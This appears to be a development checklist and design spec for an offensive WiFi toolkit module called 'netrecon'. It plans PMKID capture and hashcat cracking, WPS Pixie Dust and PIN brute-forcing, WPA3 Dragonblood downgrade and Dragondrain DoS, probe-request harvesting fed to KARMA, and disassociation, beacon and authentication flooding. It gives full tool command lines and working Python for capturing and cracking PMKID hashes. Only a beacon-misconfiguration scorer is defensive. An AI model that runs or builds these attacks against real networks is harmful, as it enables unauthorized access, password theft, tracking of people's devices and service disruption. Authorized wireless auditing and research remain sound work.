# 📡 Module 07 — Advanced WiFi Attacks

> **Priority**: 🟡 MEDIUM  
> **Depends on**: `01_architecture.md`, `02_mac_spoofing.md`, `05_evil_twin.md`  
> **Files**: `netrecon/modules/pmkid_attacker.py`, `netrecon/modules/karma_attacker.py`  
> **Commands**: `netrecon wifi pmkid`, `netrecon wifi wps`, `netrecon wifi probe`

---

## 🎯 Overview

Modern WiFi attack surface beyond the classic WPA2 handshake capture:
- **PMKID Attack** — clientless WPA2 cracking (no deauth needed)
- **WPS PIN Brute-Force** — exploit WPS Pixie Dust vulnerability
- **WPA3 Dragonblood** — side-channel & downgrade
- **Probe Request Harvesting** — map device history
- **Beacon Analysis** — detect hidden SSIDs, encryption misconfigs
- **Management Frame Injection** — forged Disassoc/Action frames
- **Channel-Based Attacks** — inter-channel interference

---

## ⚠️ Educational Disclaimer
> For authorized WiFi security auditing only. WPS attacks may brick some AP firmware.

---

## 📋 Checklist

### PMKID Attack (`netrecon/modules/pmkid_attacker.py`)
- [x] Class `PMKIDAttacker`:
  - [x] `__init__(interface, bssid, output_dir)`
  - [x] `capture(timeout=60) -> str` — run `hcxdumptool` and return pcapng path
  - [x] `extract_hash(pcapng_path) -> str` — run `hcxpcapngtool`, return hash file path
  - [x] `crack(hash_file, wordlist) -> str | None` — run `hashcat -m 22000`
- [x] Wrap `hcxdumptool -i {iface} -o {out}.pcapng --filterlist_ap={bssid} --enable_status=3`
- [x] Wrap `hcxpcapngtool {pcapng} -o {hash_file}`
- [x] Wrap `hashcat -m 22000 {hash_file} {wordlist} --force`
- [x] Show live `hcxdumptool` output in Rich panel (tail subprocess stdout)
- [x] Auto-open hash file after extraction, show hashcat progress bar
- [x] Fallback to `-m 16800` (older PMKID format) if 22000 finds no hashes

### WPS Attack (`netrecon/modules/wps_attacker.py`)
- [x] Detect WPS-enabled APs from scan results (check IE tags in beacon)
- [x] Class `WPSAttacker`:
  - [x] `pixie_dust(bssid, interface)` — run `reaver --pixie-dust` against target
  - [x] `pin_bruteforce(bssid, interface, delay=1.0)` — sequential PIN attack
  - [x] `pin_smart(bssid, interface)` — use Pixie Dust first, fallback to brute
- [x] Parse `reaver` output for discovered PIN and PSK
- [x] Rate limiting: respect `--delay` to avoid AP lockout
- [x] Show attack status: current PIN being tested, elapsed time, progress %

### WPS Scanner (part of recon)
- [x] Parse `airodump-ng` output for `WPS` column
- [x] Run `wash -i wlan0mon` to enumerate WPS APs with version info
- [x] Mark WPS version 1.0 (vulnerable to Pixie Dust) vs 2.0 (hardened)
- [x] Save WPS-vulnerable AP list in `output/sessions/<id>/wps_targets.json`

### Probe Request Harvester (`netrecon/modules/probe_harvester.py`)
- [x] Sniff 802.11 Probe Request frames in monitor mode
- [x] Extract: sender MAC, requested SSID, signal strength, timestamp
- [x] Build per-device history: `{ "MAC": "AA:BB:...", "probed_ssids": [...] }`
- [x] Vendor lookup on each MAC → show device type
- [x] Save to `output/sessions/<id>/probe_history.json`
- [x] Live display: scrolling table of devices + their known SSIDs
- [x] **Attack surface**: feed to KARMA module to auto-respond

### Hidden SSID Uncloaker
- [x] Detect APs broadcasting empty/null SSID (hidden networks)
- [x] Wait for probe responses from clients connecting to that AP
- [x] Extract SSID from association/probe-response frames
- [x] Display: `Hidden AP (AA:BB:CC:DD:EE:FF) → SSID: "CorpInternal"`

### Beacon Analysis
- [x] Parse all beacon frames in range
- [x] Flag security misconfigurations:
  - [x] WEP still enabled (critically broken)
  - [x] WPA (TKIP only) — weak
  - [x] No PMF/802.11w (deauth attacks possible)
  - [x] WPS v1.0 enabled
  - [x] Default/generic SSIDs (likely default password)
  - [x] Hidden SSID with clients (false security)
- [x] Score each AP: 0-100 security score
- [x] Color-coded output: 🔴 critical, 🟡 warning, 🟢 secure

### WPA3 Dragonblood Tester (`netrecon/modules/dragonblood.py`)
- [x] **Downgrade test**: Spawn WPA2-only Evil Twin → check if WPA3 clients fall back
- [x] **Dragondrain DoS**: Send repeated SAE Commit frames → test if AP throttles
  - [x] Wrap `dragondrain -i wlan0mon -t <bssid>` 
- [x] **Side-channel info**: Document CVE-2019-9494 / CVE-2019-9496 (research mode)
- [x] Flag `--research-only` requirement for Dragonblood tests

### Management Frame Injection
- [x] **Disassociation flood**: Send broadcast Disassoc frames from AP's BSSID
- [x] **Action frame injection**: Craft 802.11 Action frames (spectrum management)
- [x] **Beacon flooding (MDK4)**: Wrap `mdk4 {iface} b -s 50` for beacon flood
- [x] **Authentication flooding**: Flood AP with AUTH frames → exhaust client table

### CLI Commands
- [x] `netrecon wifi pmkid -b AA:BB:CC:DD:EE:FF -i wlan0mon` — full PMKID flow
- [x] `netrecon wifi pmkid -b AA:BB:CC:DD:EE:FF --crack -w rockyou.txt` — capture+crack
- [x] `netrecon wifi wps scan -i wlan0mon` — find WPS APs
- [x] `netrecon wifi wps attack -b AA:BB:CC:DD:EE:FF -i wlan0mon --pixie` — Pixie Dust
- [x] `netrecon wifi probe -i wlan0mon` — probe harvesting
- [x] `netrecon wifi probe --karma` — harvest + KARMA respond
- [x] `netrecon wifi beacon-audit -i wlan0mon` — security audit all APs
- [x] `netrecon wifi uncloak -b AA:BB:CC:DD:EE:FF -i wlan0mon` — reveal hidden SSID
- [x] `netrecon wifi dragonblood -b AA:BB:CC:DD:EE:FF -i wlan0mon --research-only`

---

## 🔧 PMKID Capture Implementation

```python
import subprocess, shutil
from pathlib import Path

class PMKIDAttacker:
    def capture(self, bssid, interface, timeout=60):
        out = Path("output/pmkid") / f"{bssid.replace(':','')}.pcapng"
        out.parent.mkdir(parents=True, exist_ok=True)
        
        cmd = [
            "hcxdumptool", f"-i{interface}",
            f"-o{out}", "--enable_status=3",
            f"--filterlist_ap={bssid.lower()}"
        ]
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        try:
            proc.wait(timeout=timeout)
        except subprocess.TimeoutExpired:
            proc.terminate()
        return str(out)

    def extract_hash(self, pcapng_path):
        hash_file = pcapng_path.replace(".pcapng", ".hash")
        subprocess.run(["hcxpcapngtool", pcapng_path, "-o", hash_file], check=True)
        return hash_file

    def crack(self, hash_file, wordlist):
        result = subprocess.run([
            "hashcat", "-m", "22000", hash_file, wordlist,
            "--force", "--quiet", "--show"
        ], capture_output=True, text=True)
        if result.stdout:
            # Format: hash:password
            return result.stdout.split(":")[-1].strip()
        return None
```

---

## 🧪 Tests
- [x] Test PMKID subprocess command construction
- [x] Test hash extraction output parsing
- [x] Test WPS AP detection from beacon IE tags
- [x] Test probe request parsing from synthetic 802.11 frames
- [x] Test beacon security scoring logic
